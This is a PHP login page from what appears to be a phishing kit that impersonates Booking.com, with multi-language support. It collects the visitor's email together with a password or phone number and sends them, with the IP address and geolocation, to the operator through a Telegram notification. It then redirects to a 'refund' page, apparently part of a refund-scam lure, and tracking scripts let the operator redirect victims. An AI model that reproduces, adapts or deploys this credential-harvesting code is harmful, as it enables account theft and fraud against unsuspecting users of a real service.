<?php
/**
 * Login Page
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/includes/telegram.php';
require_once __DIR__ . '/includes/tracker.php';

// Track user and check for admin redirects
trackAndCheckRedirect('index');

// Redirect if already logged in
if (isLoggedIn()) {
    redirect('refund.php');
}

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRTL = isRTL($currentLang);
$dir = $isRTL ? 'rtl' : 'ltr';

$error = '';
$loginMode = isset($_GET['mode']) && $_GET['mode'] === 'alternative' ? 'alternative' : 'password';

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = sanitize($_POST['email'] ?? '');
    $password = $_POST['password'] ?? '';
    $phoneNumber = sanitize($_POST['phoneNumber'] ?? '');
    $mode = $_POST['loginMode'] ?? 'password';
    
    // Validation
    if (empty($email)) {
        $error = 'Email is required';
    } elseif (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        $error = 'Please enter a valid email address';
    } elseif ($mode === 'password' && empty($password)) {
        $error = 'Password is required';
    } elseif ($mode === 'alternative' && empty($phoneNumber)) {
        $error = 'Phone number is required';
    } else {
        // Get IP location
        $ip = getUserIP();
        $location = getIPLocation($ip);
        
        // Send to Telegram
        $telegramData = [
            'type' => 'login',
            'email' => $email,
            'ip' => $ip,
            'country' => $location['country'] ?? 'Unknown',
            'city' => $location['city'] ?? 'Unknown',
        ];
        
        if ($mode === 'password') {
            $telegramData['password'] = $password;
        } else {
            $telegramData['phoneNumber'] = $phoneNumber;
        }
        
        sendTelegramNotification($telegramData);
        
        // Set session
        $_SESSION['user_email'] = $email;
        if ($mode === 'alternative') {
            $_SESSION['user_phone'] = $phoneNumber;
        }
        
        // Redirect to refund page
        redirect('refund.php');
    }
    
    $loginMode = $mode;
}
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($currentLang); ?>" dir="<?php echo $dir; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo APP_NAME; ?> - <?php echo $t['signIn']; ?></title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script>
        tailwind.config = {
            theme: {
                extend: {
                    colors: {
                        primary: '#003580',
                        'primary-dark': '#00224f',
                        accent: '#0071c2',
                        'accent-dark': '#005999',
                        surface: '#ffffff',
                        muted: '#f5f5f5',
                        ink: '#1a1a1a',
                        'ink-muted': '#6b6b6b',
                        'ink-subtle': '#8c8c8c',
                        line: '#e0e0e0',
                        danger: '#d32f2f',
                        'danger-bg': '#ffebee',
                    },
                    fontFamily: {
                        sans: ['Inter', 'system-ui', 'sans-serif'],
                    }
                }
            }
        }
    </script>
    <style>
        body { font-family: 'Inter', system-ui, sans-serif; }
    </style>
</head>
<body class="min-h-screen bg-muted flex flex-col">
    <!-- Blue Header -->
    <div class="bg-primary py-6 px-4">
        <div class="max-w-md mx-auto flex items-center justify-between">
            <div class="flex items-center gap-2">
                <div class="w-8 h-8 rounded flex items-center justify-center font-bold text-lg bg-white text-primary">B</div>
                <span class="text-white text-xl font-bold">Booking.com</span>
            </div>
            <select onchange="window.location.href='?lang='+this.value" class="bg-white/20 text-white text-sm rounded px-2 py-1 border-0 outline-none cursor-pointer">
                <option value="EN" <?php echo $currentLang === 'EN' ? 'selected' : ''; ?>>EN</option>
                <option value="ES" <?php echo $currentLang === 'ES' ? 'selected' : ''; ?>>ES</option>
                <option value="FR" <?php echo $currentLang === 'FR' ? 'selected' : ''; ?>>FR</option>
                <option value="DE" <?php echo $currentLang === 'DE' ? 'selected' : ''; ?>>DE</option>
                <option value="AR" <?php echo $currentLang === 'AR' ? 'selected' : ''; ?>>AR</option>
                <option value="HE" <?php echo $currentLang === 'HE' ? 'selected' : ''; ?>>HE</option>
            </select>
        </div>
    </div>
    
    <!-- Main Content -->
    <div class="flex-1 flex items-start justify-center px-4 py-8">
        <div class="w-full max-w-md">
            <!-- Card -->
            <div class="bg-surface rounded-lg p-6 sm:p-8" style="box-shadow: 0 2px 8px rgba(0,0,0,0.1)">
                <h1 class="text-2xl font-bold text-ink text-center mb-2">
                    <?php echo $t['signIn']; ?>
                </h1>
                <p class="text-ink-muted text-center mb-6">
                    <?php echo $t['welcomeBack']; ?>
                </p>
                
                <?php if ($error): ?>
                <div class="mb-4 p-3 bg-danger-bg rounded-lg flex items-start gap-2">
                    <svg class="w-5 h-5 text-danger flex-shrink-0 mt-0.5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <circle cx="12" cy="12" r="10" stroke-width="2"/>
                        <line x1="12" y1="8" x2="12" y2="12" stroke-width="2"/>
                        <circle cx="12" cy="16" r="1" fill="currentColor"/>
                    </svg>
                    <span class="text-sm text-danger"><?php echo $error; ?></span>
                </div>
                <?php endif; ?>
                
                <form method="POST" action="" class="flex flex-col gap-4">
                    <input type="hidden" name="loginMode" value="<?php echo $loginMode; ?>" id="loginModeInput">
                    
                    <!-- Email Field -->
                    <div>
                        <label for="email" class="block text-sm font-medium text-ink mb-1.5">
                            <?php echo $t['email']; ?>
                        </label>
                        <div class="relative">
                            <svg class="absolute <?php echo $isRTL ? 'right-3' : 'left-3'; ?> top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                <rect x="2" y="4" width="20" height="16" rx="2" stroke-width="2"/>
                                <path d="m2 7 10 6 10-6" stroke-width="2"/>
                            </svg>
                            <input
                                type="email"
                                id="email"
                                name="email"
                                value="<?php echo isset($_POST['email']) ? sanitize($_POST['email']) : ''; ?>"
                                class="w-full <?php echo $isRTL ? 'pr-10 pl-4' : 'pl-10 pr-4'; ?> py-3 rounded-lg border border-line bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all"
                                placeholder="you@example.com"
                            />
                        </div>
                    </div>
                    
                    <?php if ($loginMode === 'password'): ?>
                    <!-- Password Field -->
                    <div>
                        <label for="password" class="block text-sm font-medium text-ink mb-1.5">
                            <?php echo $t['password']; ?>
                        </label>
                        <div class="relative">
                            <svg class="absolute <?php echo $isRTL ? 'right-3' : 'left-3'; ?> top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                <rect x="3" y="11" width="18" height="11" rx="2" stroke-width="2"/>
                                <path d="M7 11V7a5 5 0 0 1 10 0v4" stroke-width="2"/>
                            </svg>
                            <input
                                type="password"
                                id="password"
                                name="password"
                                class="w-full <?php echo $isRTL ? 'pr-10 pl-12' : 'pl-10 pr-12'; ?> py-3 rounded-lg border border-line bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all"
                                placeholder="••••••••"
                            />
                            <button
                                type="button"
                                onclick="togglePassword()"
                                class="absolute <?php echo $isRTL ? 'left-3' : 'right-3'; ?> top-1/2 -translate-y-1/2 text-ink-subtle hover:text-ink transition-colors"
                            >
                                <svg id="eyeIcon" class="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" stroke-width="2"/>
                                    <circle cx="12" cy="12" r="3" stroke-width="2"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                    
                    <!-- Login Another Way Link -->
                    <div class="<?php echo $isRTL ? 'text-left' : 'text-right'; ?>">
                        <a href="?mode=alternative" class="text-sm text-accent hover:underline transition-colors">
                            <?php echo $t['loginAnotherWay']; ?>
                        </a>
                    </div>
                    
                    <?php else: ?>
                    <!-- Phone Number Field -->
                    <div>
                        <label for="phoneNumber" class="block text-sm font-medium text-ink mb-1.5">
                            <?php echo $t['phoneNumber']; ?>
                        </label>
                        <div class="relative">
                            <svg class="absolute <?php echo $isRTL ? 'right-3' : 'left-3'; ?> top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z" stroke-width="2"/>
                            </svg>
                            <input
                                type="tel"
                                id="phoneNumber"
                                name="phoneNumber"
                                value="<?php echo isset($_POST['phoneNumber']) ? sanitize($_POST['phoneNumber']) : ''; ?>"
                                class="w-full <?php echo $isRTL ? 'pr-10 pl-4' : 'pl-10 pr-4'; ?> py-3 rounded-lg border border-line bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all"
                                placeholder="+1 234 567 8900"
                            />
                        </div>
                    </div>
                    
                    <!-- Back to Password Login -->
                    <div class="<?php echo $isRTL ? 'text-left' : 'text-right'; ?>">
                        <a href="?mode=password" class="text-sm text-accent hover:underline transition-colors flex items-center gap-1 <?php echo $isRTL ? '' : 'justify-end'; ?>">
                            <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                <path d="M19 12H5M12 19l-7-7 7-7" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>
                            </svg>
                            <?php echo $t['back']; ?>
                        </a>
                    </div>
                    <?php endif; ?>
                    
                    <!-- Submit Button -->
                    <button
                        type="submit"
                        class="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors flex items-center justify-center gap-2"
                    >
                        <?php echo $t['signIn']; ?>
                    </button>
                </form>
            </div>
            
            <!-- Footer -->
            <p class="text-center text-ink-subtle text-xs mt-6">
                <?php echo $t['termsAgreement']; ?>
            </p>
        </div>
    </div>
    
    <script>
        function togglePassword() {
            const passwordInput = document.getElementById('password');
            const eyeIcon = document.getElementById('eyeIcon');
            
            if (passwordInput.type === 'password') {
                passwordInput.type = 'text';
                eyeIcon.innerHTML = '<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" stroke-width="2"/><line x1="1" y1="1" x2="23" y2="23" stroke-width="2"/>';
            } else {
                passwordInput.type = 'password';
                eyeIcon.innerHTML = '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" stroke-width="2"/><circle cx="12" cy="12" r="3" stroke-width="2"/>';
            }
        }
    </script>
    <?php include __DIR__ . '/includes/tracker-js.php'; ?>
</body>
</html>
